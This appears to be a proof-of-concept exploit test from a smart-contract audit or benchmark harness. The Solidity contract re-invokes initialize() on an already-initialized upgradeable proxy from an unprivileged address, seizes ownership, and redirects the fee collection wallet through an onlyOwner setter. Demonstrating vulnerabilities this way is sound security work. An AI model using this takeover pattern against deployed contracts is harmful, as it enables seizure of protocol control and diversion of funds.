// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Attempt to re-initialize the already-initialized V5 proxy from an unprivileged attacker.
        // initialize() uses reinitializer(5), so this should revert unless the version counter was reset.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Confirm ownership by calling an onlyOwner setter.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(address(0x1234));
        assertEq(blueprint.feeCollectionWalletAddress(), address(0x1234), "onlyOwner call failed");
    }
}
